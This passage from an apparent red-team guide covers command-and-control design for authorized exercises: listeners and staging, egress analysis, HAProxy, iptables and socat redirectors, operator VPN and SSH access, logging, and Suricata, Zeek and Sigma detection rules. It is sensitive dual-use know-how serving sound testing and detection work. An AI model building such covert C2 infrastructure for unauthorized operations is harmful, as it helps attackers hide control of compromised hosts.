| Internal only | Listener binds inside the target network via a parent agent | The peer-to-peer pattern; no external listener for those agents at all |

The pattern is chosen per target group and
recorded; mixing patterns inside one exercise is
normal, and the diagram must show which agents
terminate where.

### Bind, advertise, and the two-address rule

Every listener has two addresses that must not be
confused:

- The bind address: the interface and port the
  software actually listens on.
- The advertised address: the host and port the
  agent is told to contact — the redirector's, in
  any design with a redirector.

A build error that advertises the bind address
publishes the team server to every agent and to
anyone who recovers an agent's configuration.
Pre-flight checks verify the advertised values in
the generated payloads themselves — by inspecting
the payload's configuration as generated, in the
lab — not by trusting the console fields that
were supposed to produce them.

### Staging: the first exchange

Staging is the pattern where a small initial
component fetches the full agent at first run.

What staging buys:

- A small initial artefact for delivery by the
  exercise's approved access method.
- The full agent delivered over the channel,
  where its transfer can be shaped and logged.

What staging costs, stated for the report:

- The staging exchange is the channel's most
  distinctive moment: a first-seen host fetching
  a large object in a fixed shape, immediately
  before the polling rhythm begins.
  Defenders are taught to hunt exactly this
  sequence, and the ground-truth pack must give
  them the staging URIs, sizes, and times.
- The stager's request usually carries less
  profile shaping than the agent's own traffic;
  several frameworks' stager behaviours are
  documented separately from their profile
  systems, and assuming the profile covers the
  stager is a factual error the lab capture
  settles.
- A staged agent that cannot reach its listener
  retries or dies visibly; the failure behaviour
  is part of the staging design, tested like any
  other.

Stageless designs — the full agent in the initial
artefact — invert the trade: a larger initial
artefact and no staging exchange at all.
The design record states which pattern each
payload uses and why the exercise's detection
questions favour it.

### Listener authentication and abuse handling

An internet-facing listener will be found.
Design for the finding:

- The listener must not task, stage, or reveal
  profile internals to anything that has not
  authenticated as an agent of this operation,
  to the extent the framework's protocol allows —
  and where the protocol's early exchanges are
  unauthenticated by design, the redirector's
  profile gate is the compensating control, and
  the design says so.
- Rate handling: a listener that answers
  unlimited staging or check-in attempts from
  arbitrary sources can be used to amplify
  scanning noise into the operation's logs and,
  worse, can be induced to serve payloads to
  third parties.
  Serving an exercise payload to a stranger is
  both an incident and a scope breach; controls
  and monitoring are set accordingly.
- Everything the listener refuses is also logged:
  refusal patterns are how the operation learns
  it is being mapped.

### Payload generation as a controlled build

Generation parameters are build inputs:

- Endpoint and listener identity.
- Sleep, jitter, working hours, kill date.
- Transport options and profile identity.
- Output format and architecture.

The generation record captures the full parameter
set, the generating operator, the framework
version, and the output hash.
Payloads are distributed to targets by the
exercise's approved handling — named systems,
named transfer method — and the inventory counts
copies: a payload generated once and copied to
five targets is five artefacts with one hash,
and teardown verifies removal five times.

### Listener engineering: build checklist

- [ ] Termination pattern per target group drawn
      and named.
- [ ] Advertised addresses verified inside the
      generated payloads, not only in console
      fields.
- [ ] Staging pattern per payload named; stager
      traffic captured in the lab and filed as
      ground truth.
- [ ] Unauthenticated behaviour of every listener
      tested from an external host.
- [ ] Generation records complete: parameters,
      operator, version, hash, copy count.

## Deep dive: Egress analysis and proxy traversal

Every channel chapter so far assumed the agent
can reach its endpoint.
Inside real enterprise networks, egress is a
designed system with opinions, and the channel
either fits it or is stopped by it.
Egress analysis is the pre-build discipline of
learning those opinions from evidence.

### The egress paths an environment may have

- A forward proxy for web traffic, possibly
  authenticated, possibly TLS-inspecting, with
  category and destination policy.
- Direct egress for specific services or server
  classes, through firewall rules.
- No egress at all for some segments, by design.
- DNS resolution through designated resolvers,
  with direct port-53 egress blocked — or, in
  weaker designs, merely unused.
- Cloud-specific paths: NAT gateways, egress
  firewalls, and service endpoints in virtual
  networks, each with their own logs.

The design question is never "can we get out"
in the abstract.
It is: which of these paths does the scope
approve for this exercise, from these named
hosts, and what does each path record?

### Learning the egress truth in the lab

Evidence sources, in order of authority:

1. The network owner's own documentation and
   policy exports for the in-scope segments.
2. Configuration of the in-scope hosts
   themselves: proxy settings in the operating
   system and in the applications the exercise's
   agents would coexist with, resolver settings,
   route tables.
3. Active lab tests from a replica host in the
   same segment: resolution behaviour, proxy
   requirements and authentication, TLS
   interception presence — detectable by
   comparing the certificate chain a test client
   receives with the chain the server knows it
   presented — blocked ports and protocols, and
   QUIC posture.

Active tests are themselves traffic.
They are run inside the exercise's authorization
— the lab segment and the test hosts are in
scope for testing — and their results are filed
as the egress annex of the design record.

### Proxy authentication and the agent

Where egress requires an authenticated proxy,
the channel inherits an identity question:

- An agent running as a service or as a user
  process sees different proxy credentials.
- The documented proxy-aware designs — PoshC2's
  design centre being the standing example —
  use the host's own configured proxy and, where
  applicable, the running user's credentials,
  so the channel's proxy records show the host's
  ordinary identity.
- Borrowing a different identity for the channel
  — a service account's proxy credential, for
  example — is an identity decision the scope
  record must name, because the proxy log will
  attribute the channel to that identity and
  incident response will start there.

### TLS interception: the channel's middle observer

Where the owner operates TLS inspection:

- The proxy terminates the agent's TLS and
  originates its own to the redirector.
  Two handshakes exist; both sides' fingerprints
  are the proxy's on one side and the agent's on
  the other, and ground truth must say which
  sensor sees which.
- The agent must trust the inspection authority
  for the channel to function — which it does
  if it uses the operating system's trust store,
  as managed hosts' applications do.
  A framework that pins its own trust decisions
  will fail against inspection, loudly, in the
  lab — a good outcome, discovered early.
- Inspection turns the channel's content visible
  to the owner's own systems.
  In an announced or purple model this is the
  intended detection surface.
  In any model, the scope record states whether
  inspection applies to the channel's segment,
  because it decides which detection claims the
  exercise can honestly make.

### Egress failure catalogue

| Failure | Appearance | Design response |
|---|---|---|
| Category block on the channel domain | Proxy denial page or 403 from the proxy | Recorded as policy working; categorization work happens before the window, per domain operations |
| Proxy authentication required and unmet | 407 responses; no connection onward | Agent proxy design corrected in the lab, or the segment is out of the channel's reach and the design changes |
| TLS interception trust failure | Handshake errors at the agent | Trust-store behaviour corrected; never solved by disabling validation on a real target |
| Direct-egress assumption false | Connections time out; no denial logged | The design moves to the proxy path the owner actually provides |
| Resolver path different from design | Channel domain resolves unexpectedly or not at all | DNS annex corrected; channel retested end to end |
| Egress IP differs from expectation | Redirector sees an unlisted source | Inventory and redirector expectations updated with the real egress addresses |

Every row discovered in the live window rather
than the lab is a small exercise failure:
recorded, owned, and fed into the next design.

### Egress analysis: build checklist

- [ ] Egress annex filed: paths, proxy behaviour,
      interception presence, resolver behaviour,
      per in-scope segment.
- [ ] Lab replica tests run for every assumption
      the channel design makes.
- [ ] Proxy identity for the channel named in
      the scope record.
- [ ] Inspection's effect on fingerprints and
      content visibility written into the ground
      truth.
- [ ] Failure catalogue reviewed; each row has
      a designed response or an accepted risk.

## Deep dive: HAProxy and simple forwarding redirectors

Apache and nginx are application-layer redirectors:
they understand HTTP and decide per request.
Two simpler families complete the engineering
picture — HAProxy, which decides per request or
per connection with a load balancer's rule
language, and packet- or stream-level forwarding,
which decides per connection and understands
nothing above it.

### HAProxy as a redirector

HAProxy is documented as a TCP and HTTP proxy and
load balancer.
As a redirector it offers precise header- and
path-based routing with mature logging.

A complete working configuration that terminates
TLS, forwards the profile to the team server, and
serves a local refusal for everything else:

```haproxy
global
    log /dev/log local0
    maxconn 2048
    daemon

defaults
    log global
    mode http
    timeout connect 5s
    timeout client 30s
    timeout server 30s

frontend channel_front
    bind *:443 ssl crt /etc/haproxy/certs/channel.pem
    # Profile gate: path prefix and User-Agent.
    acl profile_path path_beg /updates/
    acl profile_ua req.hdr(User-Agent) -m str ExerciseAgent/1.0
    use_backend team_server if profile_path profile_ua
    default_backend decoy

backend team_server
    http-request set-header X-Forwarded-Proto https
    server team1 team-server.internal.invalid:443 ssl verify required ca-file /etc/haproxy/ca/internal-ca.pem sni str(team-server.internal.invalid)

backend decoy
    http-request return status 404 content-type "text/plain" string "Not Found"
```

Documented semantics in use:

- `acl` declarations name conditions; `path_beg`
  matches a path prefix and `req.hdr` reads a
  request header, with `-m str` selecting exact
  string matching.
- `use_backend` fires when all its listed ACLs
  hold — the conjunction is the profile gate, in
  the same spirit as the Apache conditions.
- The `server` line's `ssl` and `sni` options make
  the backend connection a TLS connection with
  the correct name, and `verify required` with a
  named CA file makes the redirector authenticate
  the team server rather than accepting any
  certificate.
- The decoy backend answers with HAProxy's own
  `http-request return`, so non-profile traffic
  never leaves the front host.

Validation and reload follow the same discipline
as the other stacks:

```bash
sudo haproxy -c -f /etc/haproxy/haproxy.cfg
sudo systemctl reload haproxy
```

`haproxy -c` is the documented configuration check
mode; a failed check blocks the reload.

HAProxy versus the web servers, as a verdict for
design reviews: HAProxy's rule language and stats
are excellent and its HTTP understanding is real,
but it serves no content of its own — the decoy
is another component — so a design that needs a
believable decoy site usually pairs HAProxy in
front of, or instead chooses, a web server that
does both jobs.

### Stream-level forwarding: iptables and socat

The simplest redirector forwards connections
without reading them.

Kernel NAT forwarding with iptables, redirecting
a public port to the team server, in documented
iptables form:

```bash
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A PREROUTING -p tcp --dport 8443 \
  -j DNAT --to-destination 10.20.30.40:443
sudo iptables -t nat -A POSTROUTING -p tcp -d 10.20.30.40 --dport 443 \
  -j MASQUERADE
```

A user-space equivalent with socat, whose
documented address syntax expresses a listening
forwarder directly:

```bash
socat TCP-LISTEN:8443,reuseaddr,fork \
  TCP:team-server.internal.invalid:443
```

What this family provides and what it cannot do:

- It hides the team server's address from a
  casual observer exactly as well as the smarter
  stacks do — the agent talks to the front.
- It forwards everything that connects.
  There is no profile gate: a scanner receives
  the team server's own responses, a prober can
  fingerprint the backend through the forwarder,
  and the separation tests fail by design.
- Its logging is connection-level at best.
  The redirector evidence the report needs —
  which requests matched the profile — does not
  exist at this layer.

Verdict: stream forwarding is acceptable inside
the operator's own infrastructure — between a
front and a backend on private addressing, where
the profile gate lives elsewhere — and as a lab
convenience.
As the public face of an exercise channel it
fails this skill's redirector definition, and a
design proposing it must argue the exception
against the separation properties explicitly.

### Building the decoy

The decoy is the redirector's public content:
what the domain serves to everyone who is not
the channel.
It is an engineered artefact with requirements:

- It is real content the operation owns and may
  lawfully publish: an exercise or project site,
  documentation pages, a status page — built to
  the depth the domain's claimed purpose needs.
- It answers the paths a curious visitor and a
  categorization crawler actually request:
  the root, the common informational pages its
  own navigation promises, a favicon, a robots
  file whose contents match the site's story.
- Its errors are ordinary: the web server's own
  404 for missing pages, served by the redirector
  stack, consistent across paths — including,
  crucially, profile-shaped paths that fail the
  gate, so the gate cannot be found by comparing
  error behaviours.
- It is maintained during the window: a site
  whose every page is timestamped the morning
  the channel started is a timeline artefact.
  Content prepared at registration time, per the
  domain-operations chapter, ages honestly.
- It never imitates a real third party, never
  carries content scraped from a real service,
  and never claims an identity the operation
  does not hold.
  The imitation boundary from the traffic-shaping
  chapter applies to the decoy word for word.

Decoy depth is stated in the design record as a
sentence a reviewer can test: which visitor
classes were considered — casual, crawler,
scanner, analyst — and what each receives.

### Redirector hardening baseline

Whichever stack fronts the channel:

- Administrative access by key only, from the
  operator range, as in the Terraform example.
- Automatic security updates enabled, or a named
  operator owning the patch cadence — the record
  says which.
- Only the channel ports and the management port
  listening; the pre-live port scan from outside
  is filed as evidence.
- Time synchronized to the operation's standard,
  because redirector logs join every timeline.
- Logs shipped off the host on the agreed
  cadence; local rotation aligned so evidence is
  never rotated away before it is shipped.
- A rebuild path from filed artefacts measured
  in minutes, because the response to a burned
  or failed redirector is a rebuild from code,
  not a repair by hand.

### Redirector stacks: comparative summary

| Stack | Profile gate strength | Decoy built in | Log richness | Choose when |
|---|---|---|---|---|
| Apache mod_rewrite | Strong, multi-condition | Yes | Strong | The team reads rewrite rules fluently |
| nginx locations and map | Strong | Yes | Strong | Review clarity is prized |
| HAProxy | Strong | No | Strong | Routing is complex; decoy lives elsewhere |
| Stream forwarding | None | No | Weak | Inside the operator's own network only |

## Deep dive: Operator access — the network nobody attacks on paper

Threat models of C2 dwell on the agent's channel.
The operation's own access path — operators to
team server — is at least as sensitive: it carries
total control, and its compromise compromises
everything at once.
This deep dive engineers that path with the same
rigour as the channel.

### The access design

Components, each inventoried like channel assets:

- Operator workstations: named machines, named
  operators, disk encryption and patching owned
  by the operation's standards.
- An access network: a VPN or equivalent that
  separates operator traffic from both the
  internet and the target side.
- A jump path: team-server management interfaces
  bind to the access network only; nothing
  administrative answers on a public interface.
- Individual credentials at every layer: VPN
  identity, host account, framework account —
  three separate revocations for three separate
  events.

### WireGuard for the operator network

WireGuard is a documented, mainstream VPN whose
configuration model — peers identified by public
keys, with allowed address ranges — maps directly
onto named-operator access.

Key generation, with WireGuard's documented
tooling:

```bash
umask 077
wg genkey | tee operator-one.key | wg pubkey > operator-one.pub
```

A server-side interface configuration,
`/etc/wireguard/wg0.conf`, for the access hub on
the team-server side:

```ini
[Interface]
Address = 10.70.0.1/24
ListenPort = 51820
PrivateKey = server-private-key-from-the-operations-vault

[Peer]
# operator-one
PublicKey = operator-one-public-key
AllowedIPs = 10.70.0.2/32

[Peer]
# operator-two
PublicKey = operator-two-public-key
AllowedIPs = 10.70.0.3/32
```

An operator's client configuration:

```ini
[Interface]
Address = 10.70.0.2/24
PrivateKey = operator-one-private-key

[Peer]
PublicKey = server-public-key
Endpoint = access.example-operation.invalid:51820
AllowedIPs = 10.70.0.0/24
PersistentKeepalive = 25
```

Bringing the interface up and checking it, with
the documented `wg-quick` and `wg` tools:

```bash
sudo wg-quick up wg0
sudo wg show
```

Properties the design relies on:

- Each operator is one `[Peer]` block and one key
  pair.
  Revoking an operator is deleting one block and
  reloading — a teardown action that can be
  evidenced from the configuration diff.
- `AllowedIPs` pins each peer to its own address,
  so the team server's logs attribute connections
  to a person-shaped address, and firewall rules
  can be written per operator where the design
  needs them.
- WireGuard is quiet: a peer that does not know a
  valid key receives no replies, so the access
  port does not announce itself to scanners the
  way a TLS management service does.

Private keys live in the operation's vault and on
the named workstation, nowhere else; the server
configuration's key is protected with file
permissions restricted to root, as WireGuard's
documentation directs.

### SSH discipline on infrastructure hosts

For host administration over the access network,
the documented hardening baseline in
`/etc/ssh/sshd_config`:

```text
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
AuthenticationMethods publickey
AllowUsers operator-one operator-two
```

Applied and verified with the daemon's own tools:

```bash
sudo sshd -t
sudo systemctl reload ssh
ssh -i ~/.ssh/exercise-operator-one \
  operator-one@10.70.0.1
```

- `sshd -t` is the configuration test; it gates
  the reload exactly as the web servers' tests
  gate theirs.
- Keys are per operator and per exercise, named
  for both, and removed at teardown — the
  `authorized_keys` state at closure is diffed
  against the build record.
- Jump discipline: operators reach redirectors
  through the access network directly where the
  design allows, or via the team server as a
  jump host with SSH's documented `ProxyJump`
  option:

```bash
ssh -J operator-one@10.70.0.1 \
  operator-one@redirector.internal.invalid
```

The jump pattern keeps redirector SSH off every
network except the access path, at the price of
making the team server a transit for
administration — a dependency the failure plan
names, with the provider's console access as the
documented break-glass, itself credentialed and
logged.

### Framework access on top

The access network reaches the host; the
framework's own accounts govern the console:

- Cobalt Strike clients authenticate to the team
  server over its management port, which the
  firewall exposes only on the access interface.
- Sliver operator configurations are issued per
  operator and connect to the server's operator
  interface, likewise access-network only.
- Mythic's web interface binds behind the access
  network or a reverse proxy that enforces it,
  with individual Mythic accounts per operator.

Two layers are not redundancy; they answer
different failures.
The network layer answers "a stranger found the
port".
The account layer answers "an operator credential
was lost".
The incident plan uses the layer that matches the
event, and the logs of both layers are how the
plan proves what happened.

### Operator access: build checklist

- [ ] Access network built, with one peer and one
      key per named operator.
- [ ] Management interfaces bound to the access
      network only; verified by scanning the
      public interfaces.
- [ ] SSH baseline applied and tested; per-operator
      keys inventoried.
- [ ] Framework accounts individual and separate
      from network and host credentials.
- [ ] Revocation rehearsed for one operator end
      to end before the window opens.
- [ ] Break-glass path documented, credentialed,
      and logged.

## Deep dive: Logging architecture and the ground-truth pack

Every chapter has demanded logs.
This chapter designs them as one system, because
logs that exist in pieces, in different time
zones, under different clocks, with different
retention, fail exactly when the exercise needs
them: at reconstruction time.

### The log inventory

A complete operation produces these records:

| Record | Produced by | Answers |
|---|---|---|
| Team-server tasking log | The framework | Who tasked which agent, with what, when, and what returned |
| Operator log | The operators, contemporaneously | Why each action was taken; the intent behind the tasking record |
| Redirector access logs | Each redirector | What arrived, what matched, what was forwarded, what probed |
| Infrastructure system logs | Each host | Authentication, service events, patching, errors |
| DNS records | Resolver logs on the target side; authoritative logs on the operator side | Name traffic for DNS channels and for all channels' resolution steps |
| Cloud and SaaS audit logs | The providers | Every API call the cloud channels and provisioning made |
| Provisioning records | Terraform plans, applies, outputs | What was built, when, from which reviewed plan |
| Certificate records | Transparency logs; the CA account | What was issued, when — public and permanent |
| Defender records | The client's sensors and analysts | What was seen, alerted, and acted on, in their timeline |

The design names, for each record: its producer,
its destination, its cadence, its retention, and
its owner.
A record with no destination is a file on a host
that teardown will delete — evidence with a
self-destruct timer, discovered at report time.

### Time: the join key nobody can retrofit

- One time standard for the operation: UTC in
  every configuration, every log format, every
  operator note.
  Local times appear only as annotations with
  their zone named.
- Every host synchronized by the operating
  system's time service, and synchronization
  state checked in the pre-live verification —
  a redirector two minutes fast makes its logs
  precede the requests they answer, and
  reconstruction drowns in two minutes.
- Timestamps in the ground-truth pack are copied
  from the records, never retyped.
  A retyped timestamp is a transcription error
  waiting for a finding to depend on it.

### Shipping and protecting the records

- Logs ship off their hosts to the sink on a
  cadence shorter than any host's expected
  survival of a failure: an exercise that ships
  nightly accepts a day of evidence riding on
  its most exposed host.
- The sink is append-oriented from the shippers'
  perspective: a compromised redirector must not
  be able to rewrite the record of its own
  compromise.
  In practice this means write-only credentials
  for shipping and separate, named access for
  reading.
- Retention is set by the scope record: the
  archive location, the retention period, and
  the deletion that ends it — because operation
  logs contain target-side data and inherit its
  handling rules.

### The ground-truth pack, specified

The pack is the exercise's gift to its defenders
and its evidence to its reviewers.
It is assembled during the operation, not
reconstructed after it, and it contains:

- The channel diagram as built, with every
  component's identity: hosts, addresses,
  domains, listeners, profiles.
- The profile artefacts themselves: the
  Malleable C2 profile or its framework
  equivalent, listener configurations, redirector
  rule sets, DNS marker schemes.
- The timing truth: sleep and jitter parameters
  and models, working hours, every mid-window
  change with its time and approver.
- The identity truth: agent identifiers mapped
  to named targets, payload hashes, generation
  records.
- The traffic truth: expected URIs, headers,
  sizes, and shapes, including staging exchanges
  and failure behaviour.
- The timeline truth: window boundaries,
  interactive sessions, rotations, blocks
  observed, stop events.
- The negative truth: what the operation did
  not do — transports not used, targets never
  tasked, data classes never collected — stated
  so defenders do not hunt for phantoms the
  exercise never created.

Delivery follows the exercise model: at window
end for an unannounced model, live for a purple
model, in stages where the owners agreed stages.
The pack's completeness is scored in the report
like any other deliverable; a pack the defenders
cannot reconstruct the operation from is a
failed deliverable even if every detection
succeeded.

### Reconciliation: the daily discipline

The workflow's daily reconciliation, expanded
into its working form:

1. Compare the agent inventory with the team
   server's live view: every agent expected,
   every agent present explained.
2. Compare redirector forwarded counts with
   team-server check-in counts: large divergences
   mean probing is being forwarded, agents are
   failing after the redirector, or logging is
   broken — each a same-day investigation.
3. Compare operator log entries with tasking
   records: a task with no operator entry is an
   attribution failure; an entry with no task is
   a logging failure.
4. Review out-of-scope contact, probing spikes,
   and error rates against the stop conditions.
5. Record the reconciliation itself: who ran it,
   when, what diverged, what was done.

Fifteen disciplined minutes a day is the
difference between an operation that can be
reported and one that can only be described.

### Logging failure modes

| Failure | How it is discovered | Prevention |
|---|---|---|
| Clock skew between hosts | Impossible event orderings at reconstruction | Time sync verified pre-live and daily |
| Redirector log rotation deletes unshipped evidence | Gaps against team-server counts | Rotation aligned to shipping; sink-side completeness checks |
| Framework logging set to a level that omits tasking detail | Report-stage discovery that tasks lack parameters | Logging tested in the lab against the report's needs, not the defaults |
| Cloud audit retention shorter than the exercise | Provider console shows truncated history | Audit export scheduled from day one |
| Operator log written from memory at window end | Entries disagree with server timestamps | Contemporaneous logging as an operating rule, spot-checked in reconciliation |

### Logging architecture: build checklist

- [ ] Log inventory complete: producer,
      destination, cadence, retention, owner per
      record.
- [ ] UTC everywhere; synchronization verified
      pre-live.
- [ ] Sink accepts writes from shippers and
      nothing else; read access named.
- [ ] Ground-truth pack outline opened at build
      time and filled during the operation.
- [ ] Daily reconciliation scheduled with a
      named runner and a written output.
- [ ] Retention and archive deletion dates in
      the scope record.

## Deep dive: Detection engineering — writing the detections

Analytics find candidates; detections are the
engineered artefacts that fire on them.
This deep dive writes real detections for the
channel families of this book, in the documented
syntax of three mainstream tools, so that a
defender can adapt them and an operator can see
exactly what ground truth a detection consumes.
Every rule below is written against the exercise's
own documented profile values; in production use
the values come from the environment's threat
intelligence and baselines.

### Suricata: network signatures

Suricata rules follow the documented action,
protocol, address, and option format.
A rule for the teaching profile's check-in path
and agent string:

```text
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"Exercise profile check-in path with profile user agent"; flow:established,to_server; http.uri; content:"/updates/checkin"; http.user_agent; content:"ExerciseAgent/1.0"; classtype:trojan-activity; sid:9000101; rev:1;)
```

A rule for DNS queries with data-length subdomain
labels under the exercise's channel domain,
expressing the length analytic as a signature
for environments whose DNS detection is
signature-based:

```text
alert dns $HOME_NET any -> any any (msg:"Long subdomain query under exercise channel domain"; dns.query; content:"example-operation.invalid"; pcre:"/^[a-z2-7]{40,}\\./"; classtype:trojan-activity; sid:9000102; rev:1;)
```

Reading the rules as an engineer:

- The HTTP rule joins two content matches in one
  transaction — URI and user agent — because
  either alone fires on legitimate traffic.
  Detection quality lives in joins.
- The DNS rule's regular expression encodes the
  base32 alphabet and a length floor derived
  from the throughput arithmetic: labels shorter
  than the floor cannot carry meaningful tasking
  at the channel's rates.
  The floor is a computed value, not a guess,
  and the rule's documentation should show the
  computation.
- Signature identifiers, revisions, and
  classification are maintained like code:
  tested against captures of the exercise
  channel and of legitimate traffic before
  deployment.

Suricata's documented threshold and suppression
mechanisms tune these rules per environment;
an untuned signature that fires on the update
traffic of a sanctioned product is disabled
within a week in every real programme, and the
exercise's retest should measure precision as
well as recall.

### Zeek: behavioural detection in script

Zeek's scripting language expresses the
behavioural analytics of the earlier deep dives
directly.
The following script is a complete, working
Zeek script that notices HTTP requests matching
the teaching profile's shape and raises a notice
through Zeek's notice framework:

```zeek
@load base/frameworks/notice

module ExerciseC2;

export {
    redef enum Notice::Type += {
        Profile_Checkin,
    };

    const profile_uris: set[string] = {
        "/updates/checkin",
        "/updates/result",
    };
    const profile_agent = "ExerciseAgent/1.0";
}

event http_all_headers(c: connection, is_orig: bool,
                       hlist: mime_header_list)
    {
    if ( ! is_orig )
        return;
    if ( c$http$uri in ExerciseC2::profile_uris
         && c$http?$user_agent
         && c$http$user_agent == ExerciseC2::profile_agent )
        {
        NOTICE([$note=ExerciseC2::Profile_Checkin,
                $conn=c,
                $msg=fmt("Profile check-in from %s", c$id$orig_h)]);
        }
    }
```

And the timing analytic's skeleton — a script
that tracks per-host connection intervals to a
destination and reports when a host's intervals
to one destination stay within a tight band.
This is the honest shape of such a detector:
state per pair, a window, and a dispersion test.

```zeek
@load base/frameworks/notice

module BeaconWatch;

export {
    redef enum Notice::Type += {
        Regular_Intervals,
    };

    const min_samples = 20;
    const max_cv = 0.15;
}

global last_seen: table[addr, addr] of time;
global intervals: table[addr, addr] of vector of double;

event connection_established(c: connection)
    {
    local orig = c$id$orig_h;
    local resp = c$id$resp_h;
    local now = network_time();
    if ( [orig, resp] in last_seen )
        {
        local delta = interval_to_double(now - last_seen[orig, resp]);
        if ( [orig, resp] !in intervals )
            intervals[orig, resp] = vector();
        intervals[orig, resp][|intervals[orig, resp]|] = delta;
        if ( |intervals[orig, resp]| >= min_samples )
            {
            local samples = intervals[orig, resp];
            local n = |samples|;
            local mean = 0.0;
            for ( i in samples )
                mean += samples[i];
            mean = mean / n;
            local var_sum = 0.0;
            for ( j in samples )
                var_sum += (samples[j] - mean) ^ 2;
            local sd = sqrt(var_sum / n);
            if ( mean > 0 && sd / mean < max_cv )
                {
                NOTICE([$note=BeaconWatch::Regular_Intervals,
                        $conn=c,
                        $msg=fmt("Regular intervals to %s: mean %.1fs cv %.2f",
                                 resp, mean, sd / mean)]);
                }
            intervals[orig, resp] = vector();
            }
        }
    last_seen[orig, resp] = now;
    }
```

The script's simplifications are stated, as a
real detector's must be: it keys on addresses
rather than names, it does not persist state
across restarts, and its coefficient-of-variation
threshold of 0.15 is a starting value to tune
against the environment's legitimate timers —
the baselining work the analytics chapters
prescribed.

### Sigma: portable log detections

Sigma is a documented, open rule format for log
detections, convertible to many SIEM query
languages.
A Sigma rule for a workstation process resolving
the exercise channel domain at volume is beyond
a single event, but a Sigma rule for the
first-order artefact — a non-browser process
making the profile's web request, as recorded by
a proxy log source — has this documented shape:

```yaml
title: Exercise Profile User Agent Seen in Proxy Logs
id: 7c1e2a44-3b6d-4c2a-9e51-000000000001
status: experimental
description: Detects the exercise profile user agent in web proxy logs
references:
    - https://attack.mitre.org/techniques/T1071/001/
logsource:
    category: proxy
    product: squid
detection:
    selection:
        c-user-agent: 'ExerciseAgent/1.0'
    condition: selection
falsepositives:
    - The exercise's own lab systems during the approved window
level: medium
tags:
    - attack.command_and_control
    - attack.t1071.001
```

And a DNS-side Sigma rule for rare query types
from endpoints, against a DNS log source:

```yaml
title: Endpoint TXT Queries to a Single External Domain at Volume
id: 7c1e2a44-3b6d-4c2a-9e51-000000000002
status: experimental
description: Detects repeated TXT queries from one host under one external domain
logsource:
    category: dns
detection:
    selection:
        query_type: 'TXT'
    condition: selection | count(query) by src_ip, domain > 100
    timeframe: 1h
falsepositives:
    - Sanctioned DNS security and mail-authentication tooling
level: high
tags:
    - attack.command_and_control
    - attack.t1071.004
```

The MITRE ATT&CK tags are the real technique
identifiers: T1071.001 for web protocols under
Application Layer Protocol, and T1071.004 for
DNS.
Ground-truth packs should carry the ATT&CK
mapping for every channel in the exercise, so
detections, findings, and coverage claims share
one vocabulary with the wider field.

### Detection testing discipline

- Every detection ships with two captures: the
  exercise channel it must catch and the
  legitimate traffic it must not.
  A detection tested only on the attack is a
  hypothesis.
- Detections are versioned with the profile
  they target; when the exercise profile
  changes, the detection's test set changes
  in the same commit.
- Precision is measured on production-shaped
  data in the lab, because a rule that fires
  two hundred times a day on the real fleet
  will be tuned out before the exercise —
  and the exercise will then record a detection
  gap that is actually an engineering gap the
  retest must name correctly.

## Deep dive: Purple-team validation and measurement

The exercise's product is measured defensive
improvement.
This deep dive defines the measurements so that
reports from different exercises compare.

### The core measurements

| Measurement | Definition | Source |
|---|---|---|
| Time to detect | From the channel's first in-scope activity to the first defender record that identifies it as suspicious | Channel timeline against defender timeline |
| Time to contain | From detection to the channel being blocked or the agent isolated | Defender action records |
| Coverage | Which of the exercise's documented behaviours produced any record at all | Ground-truth behaviour list scored against logs |
| Precision of the detecting rule | True exercise alerts divided by total alerts of that rule in the window | SIEM records |
| Ground-truth completeness | Whether defenders could reconstruct the operation from the pack without operator interviews | Reviewer test |

Definitions discipline:

- "First activity" is the first staging or
  check-in event in the operator's record, not
  the first event the defenders happened to log.
- A detection that fires on a different,
  unrelated anomaly and happens to name the
  right host is scored as a detection with a
  note — the timeline matters for the retest,
  and generosity here corrupts the trend line.
- Measurements are reported per channel and per
  behaviour, never as one exercise-wide average
  that hides the DNS gap inside the HTTPS
  success.

### The retest

A finding without a retest is an opinion with a
date on it.
Retest design:

- Same channel parameters, same target set,
  same window shape — the controlled comparison
  that makes the before and after numbers
  commensurable.
- The fix under test is named per finding: a
  log source added, a rule deployed, a policy
  changed.
  Retests that change the channel and the
  defence simultaneously measure nothing.
- Retest results are appended to the original
  finding, closing the Evidence, Finding, Path
  chain the reporting chapter defined.

### Scoring exercises across a programme

Over a year of exercises, the programme-level
questions become answerable from the accumulated
records:

- Which layers improved: is time-to-detect
  falling because of better analytics, or
  because exercises reused channels the
  defenders had already tuned for?
- Which gaps recur: the same missing log source
  in three reports is a funding decision the
  organization keeps not making, and the
  programme report should say exactly that.
- Whether ground truth improved: packs that
  defenders score as complete, exercises that
  needed no reconstruction interviews.

The programme view is why this skill insists on
boring consistency — same record fields, same
measurements, same report chain — over
brilliance in any single exercise.

## Deep dive: Data handling and simulated exfiltration

A C2 channel's return path carries data, and data
is where an exercise can do real harm while
intending none.
This deep dive governs what may travel, how
exfiltration is simulated without being committed,
and how results are handled from collection to
deletion.

### Data classes for exercise traffic

| Class | Examples | Channel rule |
|---|---|---|
| Marker data | Canary strings, exercise files created for the purpose, directory listings of exercise-created folders | May travel freely within the agreed rates |
| Operational metadata | Host names, user names, process lists of in-scope systems | Travels as tasking requires; handled as client-confidential |
| Sampled real data | A bounded number of real file names or records, where the rules of engagement explicitly allow sampling to prove access | Travels only in the approved sample size; never bulk |
| Prohibited data | Personal data stores, credential databases, client secrets, anything the rules name as out of bounds | Never collected, never travels; access proven by metadata instead |

The proof-of-access question is settled in the
rules of engagement, before tooling: for most
exercise purposes, proving that a system could
read a file — its name, size, and a hash — proves
the detection point without moving the file.
Hash-based proof is the default; content moves
only when the detection question genuinely
requires content, and that requirement is written
down by the owner who bears the risk.

### Simulating exfiltration honestly

Where the exercise tests exfiltration detection:

- The payload is exercise data of realistic shape:
  generated files of the right types and sizes,
  marked internally as exercise artefacts, so a
  later discovery of the data anywhere is
  attributable and harmless.
- Volume is the test variable: staged transfers
  at the rates the scenario requires, against
  the data limits in the scope record, with the
  aggregate computed on paper first — the same
  arithmetic discipline as channel throughput.
- The destination is the operation's own
  infrastructure, always.
  Data — even simulated data — never leaves to
  a third party for realism.
- Defenders are scored on the transfer's shape,
  not on recovering content that was designed to
  be worthless.
  The report states the simulation design so
  the measurement is understood.

### Handling from collection to deletion

- Results land on the team server, which is
  inside the operation's access controls, and
  nowhere else: not in chat threads, not in
  personal cloud storage, not in the report
  beyond the bounded excerpts the report needs.
- Screenshots and captures follow the same rule;
  they are results with pictures.
- At teardown, collected data is deleted from
  the operation's systems after the report's
  evidence needs are met, and the deletion is
